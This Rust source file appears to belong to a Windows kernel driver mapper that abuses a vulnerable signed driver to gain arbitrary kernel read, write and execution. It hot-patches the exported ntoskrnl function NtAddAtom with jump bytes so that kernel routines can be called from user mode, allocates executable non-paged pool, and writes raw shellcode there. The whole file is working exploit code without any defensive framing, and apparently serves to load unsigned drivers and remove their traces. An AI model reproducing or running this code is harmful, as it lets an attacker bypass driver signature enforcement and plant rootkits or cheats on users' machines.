use std::mem;
use windows_sys::Win32::Foundation::TRUE;
use winkernl_rs::sys::{BOOLEAN, PERESOURCE, POOL_TYPE, PRTL_AVL_TABLE, PVOID};
use x86_64::VirtAddr;
use crate::DriverMap;
use crate::mapper::{FuncHook, VulnDriverMap};
use crate::mapper::err::MapErr;


pub const FUNC_HOOK_NAME: &str = "NtAddAtom";
const MODULE_HOOK: &str = "ntoskrnl.exe";
const MODULE_HOOK_PATH: &str = r"C:\Windows\System32\ntoskrnl.exe";
pub const DLL_HOOK: &str = "ntdll.dll";

pub enum ExecuteMode<'a, T: DriverMap> {
    Default(Option<FuncHook>),
    Custom(&'a dyn Fn(&mut T, VirtAddr, u64, u64, u64) -> Result<u64, T::E>),
}

impl<'a, T: DriverMap> Default for ExecuteMode<'a, T> {
    fn default() -> Self {
        ExecuteMode::Default(None)
    }
}



pub struct RsrcAcquired<'a, 'b, T: DriverMap> {
    pub mapper: &'a mut VulnDriverMap<'b, T>,
    pub rsrc: PERESOURCE
}

impl<'a, 'b, T: DriverMap> RsrcAcquired<'a, 'b, T> {
    pub fn new(mapper: &'a mut VulnDriverMap<'b, T>, rsrc: PERESOURCE) -> Result<Self, MapErr<T::E>> {
        mapper.raw_acquire_ressource_exclusive_lite(rsrc, TRUE as _)?;
        Ok(Self { mapper, rsrc })
    }
}


impl<'a, 'b, T: DriverMap> Drop for RsrcAcquired<'a, 'b, T> {
    fn drop(&mut self) {
        match self.mapper.raw_ex_release_ressource_lite(self.rsrc) {
            Ok(_) => (),
            Err(_) => panic!("Failed to release ressource")
        }
    }
}

pub struct AllocGuard<'a, 'b, T: DriverMap> {
    base: VirtAddr,
    vuln_driver: &'a mut VulnDriverMap<'b, T>,
}

impl <'a, 'b, T: DriverMap> AllocGuard<'a, 'b, T> {
    pub fn new(vuln: &'a mut VulnDriverMap<'b, T>, protect: POOL_TYPE, size: usize) -> Result<AllocGuard<'a, 'b, T>, MapErr<T::E>>  {
        let base = VirtAddr::new(vuln.alloc_pool(protect, size)?);
        Ok(AllocGuard { base, vuln_driver: vuln })
    }
}


impl <'a, 'b, T: DriverMap> Drop for AllocGuard<'a, 'b, T> {
    fn drop(&mut self) {
        match self.vuln_driver.free_pool(self.base.as_u64()) {
            Ok(_) => (),
            Err(_) => panic!("Failed to free allocation ({:#x})", self.base.as_u64())
        }
    }
}

impl<'a, T: DriverMap> VulnDriverMap<'a, T> {
    pub fn change_hook_on(&mut self, target: VirtAddr) -> Result<(), MapErr<T::E>> {
        let victim_func;
        let original_bytes;
        if let ExecuteMode::Default(func) = &mut self.option.execute_mode {
            if let Some(hook) = func.take() {
                if hook.target_func == target {
                    *func = Some(hook);
                    return Ok(());
                }
                victim_func = hook.victim_func;
                original_bytes = hook.original_bytes;
            } else {
                let exported = self.get_func_addr(MODULE_HOOK, MODULE_HOOK_PATH, FUNC_HOOK_NAME)?;
                let mut orig = vec![0u8; 14];
                self.vuln_read_memory(exported, &mut orig)?;
                victim_func = exported;
                original_bytes = orig;
            }
        } else {
            return Ok(())
        }

        let next_insn = victim_func.as_u64() + 5;
        let rel = (target.as_u64() as i64) - (next_insn as i64);
        if let Ok(rel_32) = i32::try_from(rel) {
            let rel_bytes = rel_32.to_le_bytes();
            let mut new_bytes = [0u8; 5];
            new_bytes[0] = 0xE9;
            new_bytes[1..5].copy_from_slice(&rel_bytes);
            self.vuln_write_memory(victim_func, &new_bytes)?;
        } else {
            let mut new_bytes = [0u8; 14];
            new_bytes[0] = 0xFF;
            new_bytes[1] = 0x25;
            new_bytes[2] = 0x00;
            new_bytes[3] = 0x00;
            new_bytes[4] = 0x00;
            new_bytes[5] = 0x00;
            let target_bytes = target.as_u64().to_le_bytes();
            new_bytes[6..14].copy_from_slice(&target_bytes);
            self.vuln_write_memory(victim_func, &new_bytes)?;
        }
        self.option.execute_mode = ExecuteMode::Default(Some(FuncHook { victim_func, original_bytes, target_func: target }));
        Ok(())
    }

    pub fn raw_acquire_ressource_exclusive_lite(&mut self, rsrc: PERESOURCE, b: BOOLEAN) -> Result<(), MapErr<T::E>> {
        let result = match self.option.execute_mode {
            ExecuteMode::Default(_) => {
                self.change_hook_on(self.ex_acquire_resource_exclusive_lite)?;
                unsafe {
                    let ntopen: extern "system" fn(PERESOURCE, BOOLEAN) -> BOOLEAN = mem::transmute(self.func_hooked);
                    ntopen(rsrc, b)
                }
            }
            ExecuteMode::Custom(func) => func(&mut self.mapper, self.ex_acquire_resource_exclusive_lite, rsrc as u64, b as u64, 0).map_err(MapErr::Execute)? as BOOLEAN,
        };
        if result == 0 {
            return Err(MapErr::ExAcquireError)
        }
        Ok(())
    }

    pub fn raw_ex_release_ressource_lite(&mut self, rsrc: PERESOURCE) -> Result<(), MapErr<T::E>> {
        match self.option.execute_mode {
            ExecuteMode::Default(_) => {
                self.change_hook_on(self.ex_release_resource_lite)?;
                unsafe {
                    let ntopen: extern "system" fn(PERESOURCE) = mem::transmute(self.func_hooked);
                    ntopen(rsrc);
                }
            }
            ExecuteMode::Custom(func) => func(&mut self.mapper, self.ex_release_resource_lite, rsrc as u64, 0, 0).map(|_|()).map_err(MapErr::Execute)?,
        }
        Ok(())
    }

    pub fn alloc_pool(&mut self, pool_type: POOL_TYPE, num_bytes: usize) -> Result<u64, MapErr<T::E>> {
        let base = match self.option.execute_mode {
            ExecuteMode::Default(_) => {
                self.change_hook_on(self.alloc_pool)?;
                unsafe {
                    let ntopen: extern "system" fn(POOL_TYPE, usize) -> u64 = mem::transmute(self.func_hooked);
                    ntopen(pool_type, num_bytes)
                }
            }
            ExecuteMode::Custom(func) => func(&mut self.mapper, self.alloc_pool, pool_type as u64, num_bytes as u64, 0).map_err(MapErr::Execute)?,
        };
        if base == 0 {
            return Err(MapErr::AllocationFailed);
        }
        Ok(base)
    }
    
    pub fn free_pool(&mut self, base: u64) -> Result<(), MapErr<T::E>> {
        match self.option.execute_mode {
            ExecuteMode::Default(_) => {
                self.change_hook_on(self.free_pool)?;
                unsafe {
                    let ntopen: extern "system" fn(u64) = mem::transmute(self.func_hooked);
                    ntopen(base);
                }
                Ok(())
            }
            ExecuteMode::Custom(func) => func(&mut self.mapper, self.free_pool, base, 0, 0).map(|_|()).map_err(MapErr::Execute),
        }
    }


    pub fn alloc_contiguous_memory(&mut self, num_bytes: usize, protect: u32) -> Result<u64, MapErr<T::E>> {
        let shellcode = [0x4C, 0x89, 0xC0, 0x49, 0x89, 0xD2, 0x48, 0x83, 0xEC, 0x38, 0x44, 0x89, 0x54, 0x24, 0x20, 0xC7, 0x44, 0x24, 0x28, 0x00, 0x00,
            0x00, 0x80, 0x31, 0xD2, 0x49, 0xB8, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0x7F, 0x45, 0x31, 0xC9, 0xFF, 0xD0, 0x48, 0x83, 0xC4, 0x38, 0xC3];
        let pool = AllocGuard::new(self, POOL_TYPE::NonPagedPoolExecute, shellcode.len())?;
        let base_dist = pool.base;
        pool.vuln_driver.vuln_write_memory(base_dist, &shellcode)?;
        let res = pool.vuln_driver.call_function(base_dist, num_bytes as u64, protect as u64, pool.vuln_driver.alloc_contiguous_node.as_u64(), 0)?;
        Ok(res)
    }

    pub(crate) unsafe fn raw_free_memory(&mut self, addr: u64) -> Result<(), MapErr<T::E>> {
        match self.option.execute_mode {
            ExecuteMode::Default(_) => {
                self.change_hook_on(self.free_func)?;
                unsafe {
                    let free_fn: extern "system" fn(u64) = mem::transmute(self.func_hooked);
                    free_fn(addr);
                }
                Ok(())
            }
            ExecuteMode::Custom(freer) => freer(&mut self.mapper, self.free_func, addr, 0, 0).map(|_|()).map_err(MapErr::Execute)
        }
    }

    pub fn call_function(&mut self, target_jmp: VirtAddr, rcx: u64, rdx: u64, r8: u64, r9: u64) -> Result<u64, MapErr<T::E>> {
        match self.option.execute_mode {
            ExecuteMode::Default(_) => {
                self.change_hook_on(target_jmp)?;
                unsafe {
                    let ntopen: extern "system" fn(u64, u64, u64, u64) -> u64 = mem::transmute(self.func_hooked);
                    Ok(ntopen(rcx, rdx, r8, r9))
                }
            }
            ExecuteMode::Custom(func) => func(&mut self.mapper, target_jmp, rcx, rdx, r8).map_err(MapErr::Execute),
        }
    }

    pub fn call_rtl_lookup_elm<V>(&mut self, table: PRTL_AVL_TABLE, buf: &mut V) -> Result<*const V, MapErr<T::E>> {
        match self.option.execute_mode {
            ExecuteMode::Default(_) => {
                self.change_hook_on(self.rtl_lookup_elm_table_avl)?;
                unsafe {
                    let ntopen: extern "system" fn(PRTL_AVL_TABLE, PVOID) -> PVOID = mem::transmute(self.func_hooked);
                    let result = ntopen(table, buf as *mut V as _);
                    Ok(result as *const V)
                }
            }
            ExecuteMode::Custom(func) => func(&mut self.mapper, self.rtl_lookup_elm_table_avl, table as u64, buf as *mut V as _, 0).map(|i|i as *const V).map_err(MapErr::Execute),
        }
    }

    pub fn call_rtl_delete_elm(&mut self, table: PRTL_AVL_TABLE, entry: PVOID) -> Result<bool, MapErr<T::E>> {
        match self.option.execute_mode {
            ExecuteMode::Default(_) => {
                self.change_hook_on(self.rtl_delete_elm_avl)?;
                unsafe {
                    let ntopen: extern "system" fn(PRTL_AVL_TABLE, PVOID) -> BOOLEAN = mem::transmute(self.func_hooked);
                    let result = ntopen(table, entry);
                    Ok(result != 0)
                }
            }
            ExecuteMode::Custom(func) => func(&mut self.mapper, self.rtl_delete_elm_avl, table as u64, entry as u64, 0).map(|i|i as BOOLEAN != 0).map_err(MapErr::Execute),
        }
    }
}